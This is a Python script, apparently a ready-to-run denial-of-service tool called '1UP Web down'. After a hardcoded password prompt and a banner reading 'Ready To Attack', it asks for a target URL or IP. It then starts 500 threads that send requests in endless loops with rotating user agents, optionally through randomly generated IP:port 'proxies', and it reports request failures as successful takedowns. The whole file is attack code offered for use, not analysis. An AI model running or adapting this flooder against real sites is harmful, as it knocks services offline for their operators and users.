#Git & Telegram : @esfelurm
import datetime
import socket
import threading
import urllib.request
import argparse
import random
import os
import sys
import time
from user_agent import generate_user_agent
from urllib.request import ProxyHandler, build_opener
from pyfiglet import Figlet

# ─── Color Palette ───────────────────────────────
C   = '\033[1;36m'   # Cyan
M   = '\033[1;35m'   # Magenta
B   = '\033[1;34m'   # Blue
Y   = '\033[1;33m'   # Yellow
W   = '\033[1;37m'   # White
G   = '\033[1;32m'   # Green
R   = '\033[1;31m'   # Red
RST = '\033[0m'      # Reset

PASSWORD = '1122'
BOX_W = 62


def clear():
    os.system('cls' if os.name == 'nt' else 'clear')


def _draw_box(lines, border_color):
    print(f'{border_color}╔{"═" * BOX_W}╗{RST}')
    for text, color in lines:
        print(f'{border_color}║{color}{text.center(BOX_W)}{border_color}║{RST}')
    print(f'{border_color}╚{"═" * BOX_W}╝{RST}')


# ─── Banner 1 : Password / Lock Screen (SAFE) ───
def show_banner_1():
    clear()
    fig = Figlet(font='standard')
    raw = fig.renderText('1UP Web down').rstrip('\n')
    palette = [C, M, B]
    for i, line in enumerate(raw.split('\n')):
        print(f'{palette[i % 3]}{line}{RST}')
    print()
    _draw_box([
        ('A U T H E N T I C A T I O N', W),
        ('Restricted  -  Password Required', B),
    ], M)
    print()


# ─── Banner 2 : Unlocked + Credit (SAFE) ────────
def show_banner_2():
    clear()
    fig = Figlet(font='doom')
    raw = fig.renderText('1UP Web down').rstrip('\n')
    palette = [G, B, M]
    for i, line in enumerate(raw.split('\n')):
        print(f'{palette[i % 3]}{line}{RST}')
    print()
    _draw_box([
        ('A C C E S S   G R A N T E D', W),
        ('Welcome  -  Ready  To  Attack', B),
        ('C R E D I T :   A N S V M   S H E I K H', Y),
    ], G)
    print()


# ─── Password Gate (SAFE) ───────────────────────
def authenticate():
    for attempt in range(1, 4):
        pwd = input(f'{Y}ENTER PASSWORD {W}» ').strip()
        if pwd == PASSWORD:
            print(f'{G}[✔] Password Correct!{RST}')
            time.sleep(0.15)
            return True
        if attempt < 3:
            print(f'{R}[!] Wrong Password! Attempts left: {3 - attempt}{RST}')
        else:
            print(f'{R}[!] Access Denied. Too many failed attempts.{RST}')
    return False


# ════════════════════════════════════════════════
# ─── Attack Functions (UNCHANGED LOGIC) ──────────
# ════════════════════════════════════════════════
def linked():
    st = input(
        f'''
{M}═════════════════════════════════{RST}
{B}[1] Attack Without Proxy {RST}
{M}═════════════════════════════════{RST}
{C}[2] Attack With Proxy {RST}
{M}═════════════════════════════════{RST}
{B}[{W}⌯{B}]{Y} Choose Number {W}» '''
    )
    if st == '1':
        for _ in range(500):
            threading.Thread(target=AttackMahos).start()
    elif st == '2':
        for _ in range(500):
            threading.Thread(target=ProxyAttack).start()


def AttackMahos():
    while True:
        headers = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-us,en;q=0.5',
            'Accept-Encoding': 'gzip,deflate',
            'Accept-Charset': 'ISO-8859-1,utf-8;q=0.7,*;q=0.7',
            'Keep-Alive': '115',
            'Connection': 'keep-alive',
            'User-Agent': generate_user_agent()
        }
        try:
            req = urllib.request.urlopen(
                urllib.request.Request(url, headers=headers)
            )
            if req.status == 200:
                print(f'{B}GOOD Attack: {url}{RST}')
            else:
                print(f'{M}BAD Attack: {url}{RST}')
        except:
            print(f'{C}DOWN: {url} ✅{RST}')


def ProxyAttack():
    while True:
        ip = ".".join(str(random.randint(0, 255)) for _ in range(4))
        pl = [19, 20, 21, 22, 23, 24, 25, 80, 53, 111, 110, 443, 8080, 139, 445, 512, 513, 514, 4444, 2049, 1524, 3306, 5900]
        port = random.choice(pl)
        proxy = ip + ":" + str(port)
        headers = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-us,en;q=0.5',
            'Accept-Encoding': 'gzip,deflate',
            'Accept-Charset': 'ISO-8859-1,utf-8;q=0.7,*;q=0.7',
            'Keep-Alive': '115',
            'Connection': 'keep-alive',
            'User-Agent': generate_user_agent()
        }
        try:
            proxy_handler = ProxyHandler({'http': 'http://' + proxy})
            opener = build_opener(proxy_handler)
            req = opener.open(urllib.request.Request(url, headers=headers))
            if req.status == 200:
                print(f'{B}GOOD Attack: {url} | {proxy}{RST}')
            else:
                print(f'{M}BAD Attack: {url} | {proxy}{RST}')
        except:
            print(f'{C}DOWN: {url} | ✅{RST}')


# ════════════════════════════════════════════════
# ─── RUN FLOW ────────────────────────────────────
# ════════════════════════════════════════════════
show_banner_1()

if not authenticate():
    sys.exit(1)

show_banner_2()

url = input(f'{Y}ENTER URL OR IP ADDRESS : {W}')
linked()